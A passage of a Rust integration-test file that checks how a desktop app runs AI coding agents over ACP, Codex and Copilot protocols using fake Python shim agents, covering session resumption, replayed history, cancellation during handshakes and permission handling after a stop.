        "sid-resumed",
        Some("acp-resumed-77"),
        Some(&endpoint),
        None,
    )
    .unwrap();
    let (tx_r, _rx_r) = mpsc::unbounded_channel();
    let (_stop_r, stop_rx_r) = oneshot::channel();
    let resume_out = run(resume_plan, OutputFormat::Acp, tx_r, stop_rx_r).await;
    match resume_out.status {
        RunStatus::Completed { final_text } => {
            assert!(final_text.contains("sid=acp-resumed-77"), "{final_text}");
        }
        other => panic!("expected ACP session/load resume to complete, got {other:?}"),
    }

    // Stop during a stalled ACP handshake returns Stopped promptly instead of waiting 30s.
    let hanging_profile = AgentProfile {
        command: format!("\"{}\" acp --hang-init", shim.display()),
        ..profile
    };
    let hang_plan =
        build_invocation(&hanging_profile, &answer_action, "hi", "sid-h", None, None).unwrap();
    let (tx_h, _rx_h) = mpsc::unbounded_channel();
    let (stop_tx_h, stop_rx_h) = oneshot::channel();
    let marker_dir = dir.path().to_path_buf();
    let trigger = tokio::spawn(async move {
        wait_for_marker(&marker_dir, "acp-init-reached").await;
        let _ = stop_tx_h.send(());
    });
    let hang_out = tokio::time::timeout(
        Duration::from_secs(20),
        run(hang_plan, OutputFormat::Acp, tx_h, stop_rx_h),
    )
    .await
    .expect("stop during handshake must not hang");
    let _ = trigger.await;
    assert_eq!(hang_out.status, RunStatus::Stopped);
}

#[tokio::test]
async fn an_acp_prompt_counts_as_taken_once_the_agent_asks_for_the_clients_files_or_terminals() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let profile = AgentProfile {
        id: "agy-action".to_owned(),
        name: "Antigravity Action".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut action = AgentAction::answer_this("agy-action");
    action.working_dir = dir.path().to_string_lossy().into_owned();
    // The agent works on the prompt only through the client's files or terminals, which the
    // client refuses, and then dies before it reports or answers anything. It had the prompt, so
    // a wakeup or feedback the run carries is spent. A request for another session it holds says
    // nothing about this prompt: the app keeps what the run carries.
    for (prompt, taken) in [
        ("DIE_AFTER_FILE_READ", true),
        ("DIE_AFTER_TERMINAL", true),
        ("DIE_AFTER_FILE_READ_OF_FOREIGN", false),
    ] {
        let plan = build_invocation(&profile, &action, prompt, "sid-client", None, None).unwrap();
        let (tx, mut rx) = mpsc::unbounded_channel();
        let (_stop, stop_rx) = oneshot::channel();
        let out = run(plan, OutputFormat::Acp, tx, stop_rx).await;
        assert!(
            matches!(out.status, RunStatus::Failed { .. }),
            "{prompt}: {:?}",
            out.status
        );
        let mut sent = 0;
        while let Ok(update) = rx.try_recv() {
            sent += usize::from(update == RunUpdate::PromptSent);
        }
        assert_eq!(sent, usize::from(taken), "{prompt}");
    }
}

#[tokio::test]
async fn history_an_acp_agent_replays_after_loading_the_session_does_not_take_up_the_prompt() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let profile = AgentProfile {
        id: "agy-action".to_owned(),
        name: "Antigravity Action".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut action = AgentAction::answer_this("agy-action");
    action.working_dir = dir.path().to_string_lossy().into_owned();
    // A continuation loads the session first. An agent that replays its conversation only after
    // answering `session/load`, and not to an answer, may go on after the prompt: that is not work on
    // the prompt, also when the agent then dies before it read it, and the app keeps what the run
    // carries. Its answer still counts. Neither that history nor what follows it before a request
    // is part of the answer, because the two cannot be told apart. An agent that replays before
    // answering, as ACP has it, or echoes the prompt, also after context it adds, after an empty
    // chunk or line by line, is counted at its first work, which is part of the answer. A user
    // message of its own before it starts reads as history in a loaded session.
    for (session, prompt, completed, taken) in [
        ("acp-late-replay-1", "DIE_AFTER_COMMANDS", false, false),
        ("acp-late-replay-2", "DIE_AFTER_WORK", false, false),
        ("acp-late-replay-3", "QUIET_ANSWER", true, true),
        ("acp-loaded-4", "DIE_AFTER_WORK", false, true),
        ("acp-with-history-5", "DIE_AFTER_WORK", false, true),
        ("acp-loaded-6", "ECHO_THEN_DIE_AFTER_WORK", false, true),
        (
            "acp-loaded-7",
            "ECHO_CONTEXT_THEN_DIE_AFTER_WORK",
            false,
            true,
        ),
        (
            "acp-loaded-8",
            "EMPTY_FIRST_THEN_DIE_AFTER_WORK",
            false,
            true,
        ),
        (
            "acp-loaded-9",
            "ECHO_LINES_THEN_DIE_AFTER_WORK\n\nwith a second line",
            false,
            true,
        ),
        (
            "acp-loaded-10",
            "NOTE_FIRST_THEN_DIE_AFTER_WORK",
            false,
            false,
        ),
    ] {
        let plan = resume_invocation(
            &profile,
            &action,
            prompt,
            "sid-late",
            Some(session),
            None,
            None,
        )
        .unwrap();
        let (tx, mut rx) = mpsc::unbounded_channel();
        let (_stop, stop_rx) = oneshot::channel();
        let out = run(plan, OutputFormat::Acp, tx, stop_rx).await;
        assert_eq!(
            matches!(out.status, RunStatus::Completed { .. }),
            completed,
            "{session}: {:?}",
            out.status
        );
        // What the run shows: its answer, its steps and its final text.
        let mut shown = String::new();
        if let RunStatus::Completed { final_text } = &out.status {
            shown.push_str(final_text);
        }
        let mut sent = 0;
        while let Ok(update) = rx.try_recv() {
            match update {
                RunUpdate::PromptSent => sent += 1,
                RunUpdate::Event(
                    RunEvent::Text(text) | RunEvent::Step(text) | RunEvent::Final(text),
                ) => shown.push_str(&text),
                _ => {}
            }
        }
        assert_eq!(sent, usize::from(taken), "{session}");
        assert!(!shown.contains("earlier"), "{session}: {shown}");
        assert_eq!(
            shown.contains("working"),
            taken && prompt.contains("DIE_AFTER_WORK"),
            "{session}: {shown}"
        );
    }
    let loaded = std::fs::read_to_string(dir.path().join("load.log")).unwrap();
    assert_eq!(loaded.lines().count(), 10, "{loaded}");

    // A new session has no conversation to replay: a user message the agent sends before it
    // starts does not hold back its work.
    let plan = build_invocation(
        &profile,
        &action,
        "NOTE_FIRST_THEN_DIE_AFTER_WORK",
        "sid-new",
        None,
        None,
    )
    .unwrap();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let (_stop, stop_rx) = oneshot::channel();
    let out = run(plan, OutputFormat::Acp, tx, stop_rx).await;
    assert!(
        matches!(out.status, RunStatus::Failed { .. }),
        "{:?}",
        out.status
    );
    let mut sent = 0;
    let mut answer = String::new();
    while let Ok(update) = rx.try_recv() {
        match update {
            RunUpdate::PromptSent => sent += 1,
            RunUpdate::Event(RunEvent::Text(text)) => answer.push_str(&text),
            _ => {}
        }
    }
    assert_eq!(sent, 1);
    assert_eq!(answer, "working");
    let loaded = std::fs::read_to_string(dir.path().join("load.log")).unwrap();
    assert_eq!(loaded.lines().count(), 10, "{loaded}");
}

#[tokio::test]
async fn history_an_acp_agent_replays_late_is_not_shown_as_the_panels_answer() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    // The session comes back on the picked model, so no request comes between `session/load` and
    // the question.
    let start = |saved: &str| {
        let mut config = acp_session_config(dir.path(), &shim, "--restores-model", Some(saved));
        config.model_override = Some("claude-sonnet-4.6".to_owned());
        PanelSession::start(config)
    };
    async fn ask(session: &mut PanelSession, question: &str) -> (PanelTurnOutcome, String) {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let outcome = tokio::time::timeout(
            Duration::from_secs(30),
            session.ask(question.to_owned(), question.to_owned(), tx),
        )
        .await
        .expect("the question must not hang");
        // What the panel shows while the turn runs.
        let shown: String = drained(&mut rx)
            .into_iter()
            .filter_map(|event| match event {
                PanelSessionEvent::Step(text) | PanelSessionEvent::TextDelta(text) => Some(text),
                _ => None,
            })
            .collect();
        (outcome, shown)
    }

    // The history comes first. An echo of the question ends it, and so does a request. Without
    // either, the answer cannot be told from the history: the turn says so, and is no empty
    // answer. The next question is answered as usual, also after a user message of the agent's own.
    for (saved, question, answer) in [
        ("acp-late-replay-1", "QUIET_ANSWER", None),
        ("acp-late-replay-2", "ECHO_PROMPT", None),
        (
            "acp-late-replay-3",
            "ECHO_USER_CHUNK_ANSWER",
            Some("new answer"),
        ),
        ("acp-late-replay-4", "with tools", Some("allow=allow-1")),
    ] {
        let mut session = start(saved);
        let (outcome, shown) = ask(&mut session, question).await;
        assert!(!shown.contains("earlier"), "{saved}: {shown}");
        match (&outcome, answer) {
            (PanelTurnOutcome::Completed { final_text, .. }, Some(answer)) => {
                assert!(final_text.starts_with(answer), "{saved}: {final_text}");
                assert!(shown.contains(answer), "{saved}: {shown}");
            }
            (PanelTurnOutcome::Failed { message, .. }, None) => {
                assert!(message.contains("could not be told"), "{saved}: {message}");
                assert_eq!(shown, "", "{saved}");
            }
            _ => panic!("{saved}: {outcome:?}"),
        }
        let (next, shown) = ask(&mut session, "USER_CHUNK_ANSWER").await;
        assert!(
            matches!(&next, PanelTurnOutcome::Completed { final_text, .. } if final_text == "new answer"),
            "{saved}: {next:?}"
        );
        assert!(shown.contains("new tool"), "{saved}: {shown}");
        session.shutdown();
    }

    // A stopped question the agent may not have read: the history can still come with the next.
    let mut session = start("acp-loaded-5");
    let interrupt = session.interrupt_handle();
    let ((stopped, _), ()) = tokio::join!(ask(&mut session, "REPLAY_AFTER_CANCEL"), async {
        wait_for_marker(dir.path(), "acp-waits-for-cancel").await;
        interrupt.interrupt();
    });
    assert!(
        matches!(&stopped, PanelTurnOutcome::Interrupted { partial_text, .. } if partial_text.is_empty()),
        "{stopped:?}"
    );
    let (next, shown) = ask(&mut session, "ECHO_USER_CHUNK_ANSWER").await;
    assert!(
        matches!(&next, PanelTurnOutcome::Completed { final_text, .. } if final_text == "new answer"),
        "{next:?}"
    );
    assert!(!shown.contains("earlier"), "{shown}");
    session.shutdown();

    // A question stopped while the history comes shows none of it.
    let mut session = start("acp-late-replay-6");
    let interrupt = session.interrupt_handle();
    std::fs::remove_file(dir.path().join("acp-waits-for-cancel")).unwrap();
    let ((stopped, shown), ()) = tokio::join!(ask(&mut session, "REPLAY_AFTER_CANCEL"), async {
        wait_for_marker(dir.path(), "acp-waits-for-cancel").await;
        interrupt.interrupt();
    });
    assert!(
        matches!(&stopped, PanelTurnOutcome::Interrupted { partial_text, .. } if partial_text.is_empty()),
        "{stopped:?}"
    );
    assert_eq!(shown, "");
    session.shutdown();

    // Stopped in the middle of it: the rest comes with the next question, and is not its answer.
    let mut session = start("acp-loaded-7");
    let interrupt = session.interrupt_handle();
    std::fs::remove_file(dir.path().join("acp-waits-for-cancel")).unwrap();
    let ((stopped, _), ()) = tokio::join!(ask(&mut session, "CANCEL_IN_REPLAY"), async {
        wait_for_marker(dir.path(), "acp-waits-for-cancel").await;
        interrupt.interrupt();
    });
    assert!(
        matches!(&stopped, PanelTurnOutcome::Interrupted { .. }),
        "{stopped:?}"
    );
    let (next, shown) = ask(&mut session, "ECHO_USER_CHUNK_ANSWER").await;
    assert!(
        matches!(&next, PanelTurnOutcome::Completed { final_text, .. } if final_text == "new answer"),
        "{next:?}"
    );
    assert!(!shown.contains("earlier"), "{shown}");
    session.shutdown();
}

#[tokio::test]
async fn a_replay_the_answer_to_session_load_cuts_in_two_is_never_the_answer() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let sonnet = "claude-sonnet-4.6";
    // What the agent sends before it answers `session/load`, right after that, and once it has the
    // question; the model, which another than the session's is set in between; and whether the
    // answer can be told. History says "past", the answer "new".
    type Parts = &'static [&'static str];
    let cases: [(&str, Parts, Parts, Parts, &str, bool); 14] = [
        // Cut after a question: the rest is read before the new question goes out.
        (
            "after-question",
            &["user past question"],
            &["agent past answer"],
            &["agent new ", "agent answer"],
            sonnet,
            true,
        ),
        (
            "after-question-slow",
            &["user past question"],
            &["pause", "agent past answer"],
            &["agent new answer"],
            sonnet,
            true,
        ),
        (
            "in-answer",
            &["user past question", "agent past"],
            &[
                "agent past answer",
                "tool:t0 past tool",
                "tool_update:t0 past tool",
                "user past question 2",
                "agent past answer 2",
            ],
            &["agent new answer"],
            sonnet,
            true,
        ),
        // Some came late, and that does not end with an answer: more can come with the new one.
        (
            "goes-on",
            &["user past question"],
            &["agent past answer", "user past question 2"],
            &["agent past answer 2", "agent new answer"],
            sonnet,
            false,
        ),
        (
            "goes-on-while-model-is-set",
            &["user past question"],
            &["agent past answer", "user past question 2"],
            &["agent past answer 2", "agent new answer"],
            "gpt-5-mini",
            false,
        ),
        (
            "goes-on-then-echo",
            &["user past question"],
            &["tool:t0 past tool"],
            &["agent past answer", "user PROMPT", "agent new answer"],
            sonnet,
            true,
        ),
        // All of the rest comes after the question, and its ids or its question show it.
        (
            "in-tool-call",
            &["user past question", "tool:t0 past tool"],
            &[],
            &[
                "tool_update:t0 past tool",
                "agent past answer",
                "agent new answer",
            ],
            sonnet,
            false,
        ),
        (
            "in-message",
            &["user past question", "agent:m1 past"],
            &[],
            &["agent:m1 past answer", "agent:m2 new answer"],
            sonnet,
            false,
        ),
        (
            "between-turns",
            &["user past question", "agent past answer"],
            &[],
            &[
                "user past question 2",
                "agent past answer 2",
                "agent new answer",
            ],
            sonnet,
            false,
        ),
        // Agents that replay as ACP has it: also after a turn that was stopped, with a tool call
        // id used again, or with a greeting before the question.
        (
            "whole",
            &["user:m1 past question", "agent:m2 past answer"],
            &[],
            &["thought:m3 new thought", "agent:m3 new answer"],
            sonnet,
            true,
        ),
        (
            "whole-stopped",
            &[
                "user past question",
                "agent past answer",
                "user past question 2",
            ],
            &[],
            &["agent new answer"],
            sonnet,
            true,
        ),
        (
            "whole-stopped-in-tool-call",
            &["user past question", "tool:t0 past tool"],
            &[],
            &["tool:t0 new tool", "tool_update:t0", "agent new answer"],
            sonnet,
            true,
        ),
        (
            "whole-and-greeting",
            &["user past question", "agent past answer"],
            &["agent past greeting"],
            &["agent new answer"],
            sonnet,
            true,
        ),
        ("none", &[], &[], &["agent new answer"], sonnet, true),
    ];
    let replays: serde_json::Map<String, serde_json::Value> = cases
        .iter()
        .map(|(name, before, after, asked, ..)| {
            let parts = serde_json::json!([before, after, asked]);
            ((*name).to_owned(), parts)
        })
        .collect();
    std::fs::write(
        dir.path().join("cut_replays.json"),
        serde_json::to_vec(&replays).unwrap(),
    )
    .unwrap();

    let action_profile = AgentProfile {
        id: "agy-action".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut action = AgentAction::answer_this("agy-action");
    action.working_dir = dir.path().to_string_lossy().into_owned();
    for (name, _, _, asked, model, told) in cases {
        let mut config = acp_session_config(dir.path(), &shim, "--restores-model", Some(name));
        config.model_override = Some(model.to_owned());
        let mut session = PanelSession::start(config);
        let (tx, mut rx) = mpsc::unbounded_channel();
        let plan = resume_invocation(
            &action_profile,
            &action,
            "CUT_REPLAY",
            "sid-cut",
            Some(name),
            None,
            None,
        )
        .unwrap();
        let (run_tx, mut run_rx) = mpsc::unbounded_channel();
        let (_stop, stop_rx) = oneshot::channel();
        let (outcome, run_outcome) = tokio::time::timeout(Duration::from_secs(30), async {
            tokio::join!(
                session.ask("CUT_REPLAY".to_owned(), "CUT_REPLAY".to_owned(), tx),
                run(plan, OutputFormat::Acp, run_tx, stop_rx)
            )
        })
        .await
        .expect("the question must not hang");
        session.shutdown();

        let shown = format!("{:?}", drained(&mut rx));
        assert!(!shown.contains("past"), "{name}: {shown}");
        match &outcome {
            PanelTurnOutcome::Completed { final_text, .. } if told => {
                assert_eq!(final_text, "new answer", "{name}");
            }
            PanelTurnOutcome::Failed { message, .. } if !told => {
                assert!(message.contains("could not be told"), "{name}: {message}");
            }
            _ => panic!("{name}: {outcome:?}"),
        }
        // A message action goes the same way, but not by an echo, and the reply counts as taken.
        let told = told && !asked.contains(&"user PROMPT");
        let expected = if told {
            "new answer"
        } else {
            "could not be told"
        };
        assert!(
            matches!(&run_outcome.status, RunStatus::Completed { final_text } if final_text.contains(expected)),
            "{name}: {:?}",
            run_outcome.status
        );
        let updates = drained(&mut run_rx);
        assert!(updates.contains(&RunUpdate::PromptSent), "{name}");
        let shown = format!("{updates:?}");
        assert!(!shown.contains("past"), "{name}: {shown}");
    }
}

#[tokio::test]
async fn copilot_preset_runs_over_acp_discovers_models_and_keeps_persistent_session() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "copilot", &python, FAKE_ACP_SCRIPT);
    let profile = AgentProfile {
        id: "copilot-test".to_owned(),
        name: "Copilot CLI".to_owned(),
        command: format!(
            "\"{}\" -p {{prompt}} --output-format json --session-id {{session_id}}",
            shim.display()
        ),
        output: OutputFormat::CopilotJsonl,
        ..AgentProfile::default()
    };
    assert_eq!(detect_panel_protocol(&profile), PanelProtocol::Acp);

    // Live model discovery works through ACP configOptions without running `-p`.
    let models = list_panel_models(&profile).await.result.unwrap();
    assert_eq!(
        models,
        vec![
            PanelModelOption {
                id: "gpt-5-mini".to_owned(),
                label: "GPT-5 Mini".to_owned(),
                is_default: true,
            },
            PanelModelOption {
                id: "claude-sonnet-4.6".to_owned(),
                label: "Claude Sonnet 4.6".to_owned(),
                is_default: false,
            },
        ]
    );

    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: "Read-only.".to_owned(),
        resume_session_id: None,
        model_override: Some("claude-sonnet-4.6".to_owned()),
        mcp: Some(McpEndpoint {
            url: "http://127.0.0.1:41234/mcp-readonly".to_owned(),
            token: "copilot-tok".to_owned(),
        }),
        mcp_config_directory: None,
    });
    assert_eq!(session.protocol(), PanelProtocol::Acp);

    let (tx1, _rx1) = mpsc::unbounded_channel();
    let out1 = session
        .ask(
            "first copilot acp".to_owned(),
            "first copilot acp".to_owned(),
            tx1,
        )
        .await;
    match out1 {
        PanelTurnOutcome::Completed {
            final_text,
            session_id,
        } => {
            assert_eq!(session_id.as_deref(), Some("acp-session-99"));
            assert!(final_text.contains("allow=allow-1"), "{final_text}");
            assert!(final_text.contains("deny=deny-2"), "{final_text}");
            assert!(final_text.contains("mode=plan"), "{final_text}");
            assert!(final_text.contains("turns=1"), "{final_text}");
            assert!(
                final_text.contains("http://127.0.0.1:41234/mcp-readonly"),
                "{final_text}"
            );
        }
        other => panic!("expected copilot ACP completion, got {other:?}"),
    }

    let (tx2, _rx2) = mpsc::unbounded_channel();
    let out2 = session
        .ask("second copilot acp".to_owned(), "FRESH".to_owned(), tx2)
        .await;
    match out2 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("turns=2"), "{final_text}");
        }
        other => panic!("expected copilot ACP turn 2 completion, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn cancelling_during_codex_and_acp_handshake_never_submits_prompt() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let codex_shim = write_shim(dir.path(), "codex", &python, FAKE_CODEX_SCRIPT);
    let acp_shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);

    // 1. Codex hanging in `initialize` is interrupted promptly and never receives `turn/start`.
    let codex_profile = AgentProfile {
        id: "codex-hang".to_owned(),
        name: "Codex Hang".to_owned(),
        command: format!("\"{}\" -m hang-init", codex_shim.display()),
        output: OutputFormat::Text,
        ..AgentProfile::default()
    };
    let mut codex_session = PanelSession::start(PanelSessionConfig {
        profile: codex_profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let codex_interrupt = codex_session.interrupt_handle();
    let marker_dir = dir.path().to_path_buf();
    let stopper = tokio::spawn(async move {
        wait_for_marker(&marker_dir, "codex-init-reached").await;
        codex_interrupt.interrupt();
    });
    let (tx_c, _rx_c) = mpsc::unbounded_channel();
    let codex_out = tokio::time::timeout(
        Duration::from_secs(20),
        codex_session.ask("cancelled".to_owned(), "cancelled".to_owned(), tx_c),
    )
    .await
    .expect("interrupt during Codex handshake must not hang");
    let _ = stopper.await;
    assert!(matches!(codex_out, PanelTurnOutcome::Interrupted { .. }));
    codex_session.shutdown();

    // 2. ACP hanging in `initialize` is interrupted promptly and never receives `session/prompt`.
    let acp_profile = AgentProfile {
        id: "agy-hang".to_owned(),
        name: "ACP Hang".to_owned(),
        command: format!("\"{}\" acp --hang-init", acp_shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut acp_session = PanelSession::start(PanelSessionConfig {
        profile: acp_profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let acp_interrupt = acp_session.interrupt_handle();
    let marker_dir = dir.path().to_path_buf();
    let stopper = tokio::spawn(async move {
        wait_for_marker(&marker_dir, "acp-init-reached").await;
        acp_interrupt.interrupt();
    });
    let (tx_a, _rx_a) = mpsc::unbounded_channel();
    let acp_out = tokio::time::timeout(
        Duration::from_secs(20),
        acp_session.ask("cancelled".to_owned(), "cancelled".to_owned(), tx_a),
    )
    .await
    .expect("interrupt during ACP handshake must not hang");
    let _ = stopper.await;
    assert!(matches!(acp_out, PanelTurnOutcome::Interrupted { .. }));
    acp_session.shutdown();
}

#[tokio::test]
async fn acp_rejected_first_prompt_keeps_initial_context_and_system_prompt_pending() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let profile = AgentProfile {
        id: "agy-retry".to_owned(),
        name: "ACP Retry".to_owned(),
        command: format!("\"{}\" acp", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: "SYSTEM_RULE_READ_ONLY".to_owned(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });

    // First turn rejected by RPC error before acceptance.
    let (tx1, _rx1) = mpsc::unbounded_channel();
    let out1 = session
        .ask("REJECT_FIRST".to_owned(), "REJECT_FIRST".to_owned(), tx1)
        .await;
    assert!(matches!(out1, PanelTurnOutcome::Failed { .. }));

    // Next ask must STILL receive both the configured system prompt AND fresh_prompt!
    let (tx2, _rx2) = mpsc::unbounded_channel();
    let out2 = session
        .ask(
            "SHORT_FOLLOWUP".to_owned(),
            "FULL_INITIAL_CONTEXT ECHO_PROMPT".to_owned(),
            tx2,
        )
        .await;
    match out2 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(
                final_text.contains("SYSTEM_RULE_READ_ONLY"),
                "system prompt must stay pending after rejected first turn: {final_text}"
            );
            assert!(
                final_text.contains("FULL_INITIAL_CONTEXT"),
                "fresh context must stay pending after rejected first turn: {final_text}"
            );
        }
        other => panic!("expected retry completion, got {other:?}"),
    }

    // Subsequent accepted turn gets only the short continuing prompt without repeating system prompt.
    let (tx3, _rx3) = mpsc::unbounded_channel();
    let out3 = session
        .ask(
            "SHORT_CONTINUING ECHO_PROMPT".to_owned(),
            "FRESH".to_owned(),
            tx3,
        )
        .await;
    match out3 {
        PanelTurnOutcome::Completed { final_text, .. } => {
            assert!(final_text.contains("SHORT_CONTINUING"), "{final_text}");
            assert!(
                !final_text.contains("SYSTEM_RULE_READ_ONLY"),
                "{final_text}"
            );
        }
        other => panic!("expected continuing completion, got {other:?}"),
    }
    session.shutdown();
}

/// An agent that never reads its stdin: a large prompt fills the pipe and the write stalls.
const DEAF_AGENT_SCRIPT: &str = r#"
import os, sys, time
# The client has begun writing its question: from here on nothing more is read, so the rest of
# the large write cannot finish.
sys.stdin.buffer.read(1)
open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "deaf-writing"), "w").close()
# Far longer than the test: only the abort ends it (the process is killed on drop).
time.sleep(30)
"#;

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn shutdown_and_wait_aborts_an_actor_stuck_on_a_write_and_reports_it_unconfirmed() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "claude", &python, DEAF_AGENT_SCRIPT);
    let profile = AgentProfile {
        id: "claude-deaf".to_owned(),
        name: "Claude Deaf".to_owned(),
        command: format!("\"{}\"", shim.display()),
        output: OutputFormat::ClaudeStreamJson,
        ..AgentProfile::default()
    };
    let mut session = PanelSession::start(PanelSessionConfig {
        profile,
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let handle = session.interrupt_handle();
    // Far more than any pipe buffer: the actor is stuck writing it, not reading commands.
    let prompt = "x".repeat(8 * 1024 * 1024);
    let asking = tokio::spawn(async move {
        let (tx, _rx) = mpsc::unbounded_channel();
        session.ask(prompt.clone(), prompt, tx).await
    });
    // The agent has read the start of the question and reads no more: the write is stalled.
    wait_for_marker(dir.path(), "deaf-writing").await;
    assert!(!handle.is_closed(), "the actor is stuck on its write");

    let confirmed = tokio::time::timeout(
        Duration::from_secs(8),
        handle.shutdown_and_wait(Duration::from_millis(300)),
    )
    .await
    .expect("the wait ends at the grace, long before the agent exits");
    assert!(!confirmed, "an aborted actor is not a confirmed stop");
    assert!(handle.is_closed());
    assert!(!handle.finished_cleanly());
    let outcome = asking.await.unwrap();
    assert!(matches!(outcome, PanelTurnOutcome::Failed { .. }));
}

#[tokio::test]
async fn the_acp_test_button_runs_the_configured_command_handshake_not_version() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "example-acp", &python, FAKE_ACP_SCRIPT);
    // A server started as `example-acp serve` answers `initialize`; it need not know `--version`.
    let profile = AgentProfile {
        id: "example".to_owned(),
        name: "Example".to_owned(),
        command: format!("\"{}\" serve", shim.display()),
        output: OutputFormat::Acp,
        ..AgentProfile::default()
    };
    assert_eq!(
        agents::probe_acp_agent(&profile).await.result.as_deref(),
        Ok("ACP v1")
    );

    let unversioned = AgentProfile {
        command: format!("\"{}\" serve --no-version", shim.display()),
        ..profile.clone()
    };
    let error = agents::probe_acp_agent(&unversioned)
        .await
        .result
        .unwrap_err();
    assert!(error.contains("protocol version"), "{error}");

    let missing = AgentProfile {
        command: "rusty-teams-no-such-acp-server serve".to_owned(),
        ..profile
    };
    let error = agents::probe_acp_agent(&missing).await.result.unwrap_err();
    assert!(error.contains("cannot start"), "{error}");
}

#[tokio::test]
async fn acp_permission_requested_after_stop_is_answered_cancelled() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let mut session = PanelSession::start(PanelSessionConfig {
        profile: AgentProfile {
            id: "agy-cancel".to_owned(),
            name: "ACP Cancel".to_owned(),
            command: format!("\"{}\" acp", shim.display()),
            output: OutputFormat::Acp,
            ..AgentProfile::default()
        },
        working_dir: dir.path().to_string_lossy().into_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    });
    let interrupt = session.interrupt_handle();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let stopper = tokio::spawn(async move {
        while let Some(event) = rx.recv().await {
            if matches!(event, PanelSessionEvent::TextDelta(_)) {
                interrupt.interrupt();
                break;
            }
        }
    });
    let outcome = tokio::time::timeout(
        Duration::from_secs(10),
        session.ask(
            "PERMISSION_AFTER_CANCEL".to_owned(),
            "PERMISSION_AFTER_CANCEL".to_owned(),
            tx,
        ),
    )
    .await
    .unwrap();
    let _ = stopper.await;
    match outcome {
        // The tool is one the read-only policy would allow, yet nothing is granted after Stop.
        PanelTurnOutcome::Interrupted { partial_text, .. } => {
            assert_eq!(partial_text, "acp-partial|perm=cancelled:");
        }
        other => panic!("expected the cancelled turn, got {other:?}"),
    }
    session.shutdown();
}

#[tokio::test]
async fn acp_reopened_session_gets_the_full_context_unless_it_answered_before() {
    let Some(python) = python_binary() else {
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let shim = write_shim(dir.path(), "acp-agent", &python, FAKE_ACP_SCRIPT);
    let ask_resumed = |resume: &str| {
        let mut session = PanelSession::start(PanelSessionConfig {
            profile: AgentProfile {
                id: "agy-load".to_owned(),
                name: "ACP Load".to_owned(),
                command: format!("\"{}\" acp", shim.display()),
                output: OutputFormat::Acp,
                ..AgentProfile::default()
            },
            working_dir: dir.path().to_string_lossy().into_owned(),
            system_prompt: "SYSTEM_RULE_READ_ONLY".to_owned(),
            resume_session_id: Some(resume.to_owned()),
            model_override: None,
            mcp: None,
            mcp_config_directory: None,
        });
        async move {
            let (tx, _rx) = mpsc::unbounded_channel();
            let outcome = tokio::time::timeout(
                Duration::from_secs(30),
                session.ask(
                    "SHORT ECHO_PROMPT".to_owned(),
                    "FRESH ECHO_PROMPT".to_owned(),
                    tx,
                ),
            )
            .await
            .expect("reopening the session must not hang");
            session.shutdown();
            match outcome {
                PanelTurnOutcome::Completed { final_text, .. } => final_text,
                other => panic!("expected completion, got {other:?}"),
            }
        }
    };
    // Allocated but never asked (its first question was stopped before it was sent): loading it
    // replays nothing, so the instructions and the full context still go with the next question.
    let empty = ask_resumed("acp-empty-1").await;
    assert!(empty.contains("SYSTEM_RULE_READ_ONLY"), "{empty}");
    assert!(empty.contains("FRESH"), "{empty}");
